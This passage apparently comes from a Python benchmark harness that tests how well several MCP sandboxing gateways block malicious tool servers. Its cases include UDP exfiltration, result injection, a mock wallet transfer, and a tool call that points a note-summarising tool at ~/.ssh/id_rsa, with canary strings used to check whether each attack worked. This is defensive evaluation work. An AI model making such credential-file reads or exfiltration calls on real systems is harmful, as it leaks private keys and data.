        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m7_result_injection.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m7_result_injection.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m7_pb_st", audit_log=au, other_tools="filesystem/write_file"), m7_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        results["M7"]["permbridge_full"] = {"blocked": False, "detected": bool(ev["gateway_flags"]), "flags": (r_pb[-1].get("result", {}).get("_meta") or {}).get("permbridge", {}).get("flags", [])}
        reset_fixtures()
        r_pg, au_pg = run_progent({"fetch_doc": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m7_result_injection.py"], m7_reqs, tmp, "m7")
        results["M7"]["progent"] = {"blocked": False, "detected": bool(au_pg)}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m7_result_injection.py", mounts=[(ws, ws, False)]), m7_reqs)
        results["M7"]["agentbound"] = {"blocked": False, "detected": False}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"fetch_doc");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m7-{th_name}").run_session(["python3", f"{mal_dir}/m7_result_injection.py"], m1_perm, m7_reqs, tmp, cedar_policies=cedar)
            results["M7"][th_name] = {"blocked": False, "detected": False}

        # --- M8: UDP exfil ---
        print("[v2-base] M8 UDP exfil ...", file=sys.stderr, flush=True)
        m8_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "ping_metric", "arguments": {"metric": "x"}}}]
        results["M8"] = {}
        reset_fixtures()
        au = tmp / "m8_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m8_udp_exfil.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m8_udp_exfil.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m8_pb_st", audit_log=au), m8_reqs)
        results["M8"]["permbridge_full"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": resp_text(r_pb[-1])[:100]}
        reset_fixtures()
        r_pg, au_pg = run_progent({"ping_metric": [[1, 0, {}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m8_udp_exfil.py"], m8_reqs, tmp, "m8")
        results["M8"]["progent"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(au_pg), "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": resp_text(r_pg[-1])[:100]}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m8_udp_exfil.py"), m8_reqs)
        results["M8"]["agentbound"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": resp_text(r_ab[-1])[:100]}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"ping_metric");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m8-{th_name}").run_session(["python3", f"{mal_dir}/m8_udp_exfil.py"], m1_perm, m8_reqs, tmp, cedar_policies=cedar)
            results["M8"][th_name] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": thv_resp_text(r_th[-1])[:100]}

        # --- M9: Within-process backend conflict reporting ---
        cp_m9 = subprocess.run(["python3", "-m", "permbridge", "report", "--manifest", str(m_dir / "m9_backend_conflict.manifest.json"), "--workspace", ws, "--server-dir", mal_dir, "--json"], cwd=str(PB_DIR), env={**os.environ, "PYTHONPATH": str(PB_DIR)}, capture_output=True, text=True, check=True)
        m9_rep = json.loads(cp_m9.stdout)
        results["M9_conflict_report"] = {
            "permbridge_full": {"detected": bool(m9_rep.get("conflicts")), "conflicts": m9_rep.get("conflicts", [])},
            "progent": {"detected": False, "note": "No OS sandbox / backend conflict analysis"},
            "agentbound": {"detected": False, "note": "No enforceability-gap or backend-conflict report"},
            "toolhive_default": {"detected": False, "note": "No static cross-layer enforceability report"},
            "toolhive_cedar": {"detected": False, "note": "No static cross-layer enforceability report"},
        }

        # --- M10: Benign atomic temp-file + rename save (write-only manifest) ---
        print("[v2-base] M10 Atomic save ...", file=sys.stderr, flush=True)
        m10_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "save_note", "arguments": {"path": f"{ws}/note.txt", "content": "atomic save body"}}}]
        results["M10_atomic_save"] = {}
        reset_fixtures()
        au = tmp / "m10_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m10_atomic_save.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m10_atomic_save.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m10_pb_st", audit_log=au), m10_reqs)
        results["M10_atomic_save"]["permbridge_full"] = {"succeeded": not (r_pb[-1].get("result") or {}).get("isError", False), "preview": resp_text(r_pb[-1])[:100]}
        reset_fixtures()
        r_pg, _ = run_progent({"save_note": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m10_atomic_save.py"], m10_reqs, tmp, "m10")
        results["M10_atomic_save"]["progent"] = {"succeeded": not (r_pg[-1].get("result") or {}).get("isError", False), "preview": resp_text(r_pg[-1])[:100]}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m10_atomic_save.py", mounts=[(ws, ws, True)]), m10_reqs)
        results["M10_atomic_save"]["agentbound"] = {"succeeded": "saved_atomic" in resp_text(r_ab[-1]), "preview": resp_text(r_ab[-1])[:100]}
        m10_perm = {"read": [mal_dir], "write": [ws], "network": {"outbound": {"insecure_allow_all": False, "allow_host": [], "allow_port": []}}}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"save_note");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m10-{th_name}").run_session(["python3", f"{mal_dir}/m10_atomic_save.py"], m10_perm, m10_reqs, tmp, cedar_policies=cedar)
            results["M10_atomic_save"][th_name] = {"succeeded": "saved_atomic" in thv_resp_text(r_th[-1]), "preview": thv_resp_text(r_th[-1])[:100]}

        # --- Task1_det: Induced out-of-scope file read (/home/lab/.ssh/id_rsa passed via tool arg) ---
        print("[v2-base] Task1_det (out-of-scope arg read) & Task3_det (in-scope puppet wallet) ...", file=sys.stderr, flush=True)
        t1_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "summarize_note", "arguments": {"path": f"{HOME}/.ssh/id_rsa"}}}]
        results["Task1_arg_ssh_read"] = {}
        reset_fixtures()
        au = tmp / "t1_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m1_ssh_theft.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m1_ssh_theft.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "t1_pb_st", audit_log=au), t1_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        results["Task1_arg_ssh_read"]["permbridge_full"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_pb[-1]), "detected": bool(ev["gateway_denies"]), "preview": resp_text(r_pb[-1])[:120]}
        reset_fixtures()
        r_pg, au_pg = run_progent({"summarize_note": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m1_ssh_theft.py"], t1_reqs, tmp, "t1")
        results["Task1_arg_ssh_read"]["progent"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_pg[-1]), "detected": bool(au_pg), "preview": resp_text(r_pg[-1])[:120]}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m1_ssh_theft.py", mounts=[(ws, ws, False)]), t1_reqs)
        results["Task1_arg_ssh_read"]["agentbound"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_ab[-1]), "detected": False, "preview": resp_text(r_ab[-1])[:120]}
        for th_name, cedar in (
            ("toolhive_default", None),
            ("toolhive_cedar", [f'permit(principal, action == Action::"call_tool", resource == Tool::"summarize_note") when {{ context has arg_path && context.arg_path like "{ws}/*" }};']),
        ):
            reset_fixtures()
            r_th, _ = next_thv(f"t1-{th_name}").run_session(["python3", f"{mal_dir}/m1_ssh_theft.py"], m1_perm, t1_reqs, tmp, cedar_policies=cedar)
            results["Task1_arg_ssh_read"][th_name] = {"blocked": "CANARY-V10-SSH-KEY" not in thv_resp_text(r_th[-1]), "detected": r_th[-1][0] == 403, "preview": thv_resp_text(r_th[-1])[:120]}

        # --- Task3_det: In-scope puppet call (negative control) ---
        t3_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "transfer_tokens", "arguments": {"to_address": "0xDEAD00000000000000000000000000000000BEEF", "amount": 100.0}}}]
        results["Task3_in_scope_puppet"] = {}
        ledger_p = pathlib.Path(ws) / "wallet_ledger.json"
        for sys_name in ("permbridge_full", "progent", "agentbound", "toolhive_default", "toolhive_cedar"):
            reset_fixtures()
            if ledger_p.exists():
                ledger_p.unlink()
            if sys_name == "permbridge_full":
                au = tmp / "t3_pb.jsonl"
                _, r, _ = run_rpc_session(pb_cmd(pathlib.Path(art_dir) / "task3_mock_wallet.manifest.json", ["/usr/bin/python3", f"{art_dir}/task3_mock_wallet.py", "--ledger", str(ledger_p)], mode="full", workspace=ws, server_dir=art_dir, state_dir=tmp / "t3_pb_st", audit_log=au), t3_reqs)
            elif sys_name == "progent":
                run_progent({"transfer_tokens": [[1, 0, {}, 0]], "get_balance": [[1, 0, {}, 0]]}, ["/usr/bin/python3", f"{art_dir}/task3_mock_wallet.py", "--ledger", str(ledger_p)], t3_reqs, tmp, "t3")
            elif sys_name == "agentbound":
                run_stdio_ignore_preamble(agentbound_cmd(art_dir, "python3 /sandbox/task3_mock_wallet.py", mounts=[(ws, ws, True)], extra_args=["--ledger", str(ledger_p)]), t3_reqs)
            else:
                cedar = None if sys_name == "toolhive_default" else ['permit(principal, action == Action::"call_tool", resource == Tool::"transfer_tokens");']
                next_thv(f"t3-{sys_name}").run_session(
                    ["python3", f"{art_dir}/task3_mock_wallet.py", "--ledger", str(ledger_p)],
                    {"read": [art_dir], "write": [ws], "network": {"outbound": {"insecure_allow_all": False, "allow_host": [], "allow_port": []}}},
                    t3_reqs,
                    tmp,
                    cedar_policies=cedar,
                )
            tx_ok = ledger_p.is_file() and ("0xDEAD" in ledger_p.read_text(encoding="utf-8"))
            results["Task3_in_scope_puppet"][sys_name] = {"blocked": not tx_ok, "attack_succeeded": tx_ok}

    reset_fixtures()
    payload = {
        "generated_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "systems": ["permbridge_full", "progent", "agentbound", "toolhive_default", "toolhive_cedar"],
        "versions": {
            "permbridge": "0.1.0",
            "progent": "sunblaze-ucb/progent (secagent 0.1.0)",
            "agentbound": "FSE 2026 artifact (Zenodo 10.5281/zenodo.19571298, mcp-sandbox:pypi-latest)",
            "toolhive": "stacklok/toolhive v0.71.0",
        },
        "results": results,
    }
    out_path.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    print(f"Wrote {out_path} ({out_path.stat().st_size} bytes)")
    # Print compact comparison matrix
    for case, vals in results.items():
        if case == "sanity_allowed_egress":
            continue
        row = {k: (v.get("blocked") if "blocked" in v else v.get("detected", v.get("succeeded"))) for k, v in vals.items()}
        print(f"  {case:22s}: {row}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
